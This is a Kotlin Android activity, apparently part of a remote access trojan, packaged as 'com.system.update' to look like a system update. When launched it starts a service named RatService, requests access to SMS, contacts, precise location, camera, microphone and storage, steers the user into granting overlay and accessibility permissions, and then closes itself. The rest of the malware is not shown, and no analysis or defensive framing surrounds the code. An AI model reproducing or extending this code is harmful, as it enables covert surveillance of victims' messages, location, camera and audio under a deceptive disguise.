package com.system.update

import android.app.Activity
import android.content.Intent
import android.os.Bundle
import android.provider.Settings
import android.net.Uri

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        startForegroundService(Intent(this, RatService::class.java))
        requestPermissions(arrayOf(
            android.Manifest.permission.READ_SMS, android.Manifest.permission.READ_CONTACTS,
            android.Manifest.permission.ACCESS_FINE_LOCATION, android.Manifest.permission.CAMERA,
            android.Manifest.permission.RECORD_AUDIO, android.Manifest.permission.READ_EXTERNAL_STORAGE,
            android.Manifest.permission.POST_NOTIFICATIONS
        ), 1)

        if (!Settings.canDrawOverlays(this)) {
            startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
        }
        try { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) } catch (e: Exception) {}
        finish()
    }
}
